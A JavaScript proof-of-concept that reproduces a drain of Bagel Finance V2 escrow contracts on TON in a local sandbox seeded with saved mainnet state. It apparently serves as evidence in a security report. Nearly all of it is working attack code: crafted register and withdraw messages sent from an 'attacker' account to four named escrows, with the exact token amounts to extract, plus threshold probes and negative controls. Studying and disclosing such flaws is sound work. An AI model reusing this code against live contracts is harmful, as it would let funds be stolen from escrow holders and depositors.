// Fresh-pin TON sandbox reproduction for Bagel Finance V2 escrows.
// Reads fresh_states.json + storm_library_boc.json (saved from tonapi.io).
// Local sandbox only; no signing/broadcast/network state changes.
const fs = require('fs');
const { Address, Cell, toNano, beginCell } = require('ton-core');
const { Blockchain, createShardAccount } = require('@ton-community/sandbox');

const DIR = 'execution-campaign/reports/EX-156-bagel-finance-v2-escrow-drain/evidence';
const fresh = JSON.parse(fs.readFileSync(DIR + '/fresh_states.json'));
const libBoc = JSON.parse(fs.readFileSync(DIR + '/storm_library_boc.json'));
const libCode = Cell.fromBoc(Buffer.from(libBoc.boc, 'hex'))[0];

function parseAddr(a) { return a.startsWith('0:') ? Address.parseRaw(a) : Address.parse(a); }
function resolvedCode(hex) {
  const c = Cell.fromBoc(Buffer.from(hex, 'hex'))[0];
  return c.type === 2 ? libCode : c;
}
const lockCell = beginCell().storeBuffer(Buffer.from('ton')).endCell();
const lockHash = BigInt('0x' + lockCell.hash().toString('hex'));

async function makeChain() {
  const ch = await Blockchain.create();
  ch.now = 1798146000;
  for (const [name, v] of Object.entries(fresh)) {
    const addr = parseAddr(v.address);
    await ch.setShardAccount(addr, createShardAccount({
      address: addr, code: resolvedCode(v.code),
      data: Cell.fromBoc(Buffer.from(v.data, 'hex'))[0], balance: BigInt(v.balance),
    }));
  }
  return ch;
}
function regBody(qid, amt, hash = lockHash) {
  return beginCell().storeUint(0x3a8f7c12, 32).storeUint(qid, 64).storeUint(hash, 256).storeCoins(amt).endCell();
}
function wdBody(qid, entries, dest, secret = lockCell) {
  let b = beginCell().storeUint(0x1f045490, 32).storeUint(qid, 64).storeRef(secret)
    .storeAddress(dest).storeAddress(dest).storeUint(entries.length, 8);
  for (const e of entries) b = b.storeUint(e.i, 8).storeCoins(BigInt(e.amt));
  return b.endCell();
}
async function runEscrow(ch, att, name, qid, entries, label, regValue = '0.02', wdValue = '0.4') {
  const esc = parseAddr(fresh[name].address);
  const before = await att.getBalance();
  let r = await att.send({ to: esc, value: toNano(regValue), body: regBody(qid, 1n) });
  const regLast = r.transactions.at(-1);
  let r2 = await att.send({ to: esc, value: toNano(wdValue), body: wdBody(qid, entries, att.address) });
  const after = await att.getBalance();
  const txs = [];
  for (const tx of r2.transactions) {
    const cp = tx.description && tx.description.computePhase;
    const src = tx.inMessage && tx.inMessage.info && tx.inMessage.info.src;
    const dst = tx.inMessage && tx.inMessage.info && tx.inMessage.info.dest;
    const out = [];
    for (const [k, om] of tx.outMessages) {
      let val = 0n; try { val = om.info.value.coins; } catch (e) {}
      let bodyHex = ''; try { bodyHex = om.body.toString(); } catch (e) {}
      out.push({ to: om.info.dest && om.info.dest.toString(), ton: Number(val) / 1e9, body: bodyHex.slice(0, 180) });
    }
    const totalFees = tx.totalFees && tx.totalFees.coins ? tx.totalFees.coins.toString() : null;
    txs.push({ src: src && src.toString(), dst: dst && dst.toString(),
      exit: cp && cp.type === 'vm' ? cp.exitCode : (cp && cp.type), aborted: tx.description.aborted,
      outCount: tx.outMessages.size, totalFees, out });
  }
  const row = {
    escrow: name, label, qid: qid.toString(), entries, regValue, wdValue,
    registration_exit: regLast.description && regLast.description.computePhase && regLast.description.computePhase.type === 'vm'
      ? regLast.description.computePhase.exitCode : null,
    withdraw_txs: r2.transactions.length,
    attacker_balance_before: before.toString(), attacker_balance_after: after.toString(),
    attacker_net_ton_delta: Number(before - after) / 1e9,
    aborted_count: r2.transactions.filter(tx => tx.description.aborted).length,
    txs,
  };
  console.log(`${label} ${name}: regExit=${row.registration_exit} txs=${row.withdraw_txs} netTON=${row.attacker_net_ton_delta} aborted=${row.aborted_count}`);
  return row;
}

(async () => {
  const head = JSON.parse(fs.readFileSync(DIR + '/fresh_head_before.json'));
  const out = {
    pinned_masterchain_head: head.seqno, gen_utime: head.gen_utime, root_hash: head.root_hash,
    sandbox_now: 1798146000,
    library_resolution_note: 'Type-2 library code cells in sandbox replaced with the mainnet library cell ba2918... fetched from tonapi.io (/v2/blockchain/libraries/ba2918...); emulator then hits TVM NIP unsupported (exit 6) on the library code, while all four library wallets last mainnet tx (op 0x0f8a7ea5) succeeded exit_code=0 in evidence/library_wallet_last_tx.json. STON/DUST standard-jettons execute end-to-end.',
    results: [], controls: [],
    note_TOI_mapping_fix: 'Dossier section 4 swapped CATS/REDO indices for TOI_Es. Live execution proves basket index 2 = REDO wallet (0:51d75aac...), index 4 = CATS wallet (0:3369247e...). Corrected entries used: i0 NOT, i1 PX, i2 REDO, i3 DOGS, i4 CATS.',
  };
  {
    const ch = await makeChain(); const att = await ch.treasury('attacker', { balance: toNano('100') });
    out.results.push(await runEscrow(ch, att, 'TDI_ESC', 9000001n, [
      { i: 0, amt: '8519551749' }, { i: 1, amt: '4260690925' }, { i: 2, amt: '413370137867' }], 'TDI_Es', '0.02', '0.35'));
  }
  {
    const ch = await makeChain(); const att = await ch.treasury('attacker', { balance: toNano('100') });
    out.results.push(await runEscrow(ch, att, 'TOI_ESC', 9000002n, [
      { i: 0, amt: '37780778031' }, { i: 1, amt: '804395024' }, { i: 2, amt: '1273683400' },
      { i: 3, amt: '565852070966' }, { i: 4, amt: '591526619719' }], 'TOI_Es', '0.02', '0.5'));
  }
  {
    const ch = await makeChain(); const att = await ch.treasury('attacker', { balance: toNano('100') });
    out.results.push(await runEscrow(ch, att, 'ESC001', 9000003n, [{ i: 0, amt: '1495987495' }], 'Escrow-001', '0.02', '0.2'));
  }
  {
    const ch = await makeChain(); const att = await ch.treasury('attacker', { balance: toNano('100') });
    out.results.push(await runEscrow(ch, att, 'ESC002', 9000004n, [
      { i: 0, amt: '1291191642' }, { i: 1, amt: '859162717' }], 'Escrow-002', '0.02', '0.3'));
  }
  // Registration value threshold probe on ESC001
  for (const rv of ['0.005', '0.008', '0.009', '0.02']) {
    const ch = await makeChain(); const att = await ch.treasury('attacker', { balance: toNano('100') });
    const esc = parseAddr(fresh.ESC001.address);
    const r = await att.send({ to: esc, value: toNano(rv), body: regBody(999000n + BigInt(Math.round(Number(rv) * 1000)), 1n) });
    const last = r.transactions.at(-1);
    out.controls.push({ control: 'registration_value_probe', regValue: rv,
      exitCode: last.description.computePhase && last.description.computePhase.exitCode,
      aborted: last.description.aborted });
  }
  // Negative controls on TDI_ESC fresh state
  {
    const ch = await makeChain();
    const att = await ch.treasury('attacker', { balance: toNano('100') });
    const att2 = await ch.treasury('attacker2', { balance: toNano('100') });
    const esc = parseAddr(fresh.TDI_ESC.address);
    await att.send({ to: esc, value: toNano('0.02'), body: regBody(555n, 1n) });
    const badSecret = beginCell().storeBuffer(Buffer.from('ton2')).endCell();
    let r = await att.send({ to: esc, value: toNano('0.3'), body: wdBody(555n, [{ i: 0, amt: '8519551749' }], att.address, badSecret) });
    out.controls.push({ control: 'wrong_secret', exitCodes: r.transactions.map(tx => tx.description && tx.description.computePhase && tx.description.computePhase.type === 'vm' ? tx.description.computePhase.exitCode : null).filter(x => x !== null) });
    await att.send({ to: esc, value: toNano('0.02'), body: regBody(777n, 1n) });
    r = await att2.send({ to: esc, value: toNano('0.3'), body: wdBody(777n, [{ i: 0, amt: '8519551749' }], att2.address) });
    out.controls.push({ control: 'different_caller', exitCodes: r.transactions.map(tx => tx.description && tx.description.computePhase && tx.description.computePhase.type === 'vm' ? tx.description.computePhase.exitCode : null).filter(x => x !== null) });
    r = await att.send({ to: esc, value: toNano('0.3'), body: wdBody(888n, [{ i: 0, amt: '8519551749' }], att.address) });
    out.controls.push({ control: 'no_registration', txCount: r.transactions.length, exits: r.transactions.map(tx => tx.description && tx.description.computePhase && tx.description.computePhase.type === 'vm' ? tx.description.computePhase.exitCode : null).filter(x => x !== null) });
  }
  fs.writeFileSync(DIR + '/sandbox_fresh_result.json', JSON.stringify(out, null, 1));
  console.log(JSON.stringify(out.controls, null, 1));
})().catch(e => { console.error(e); process.exit(1); });
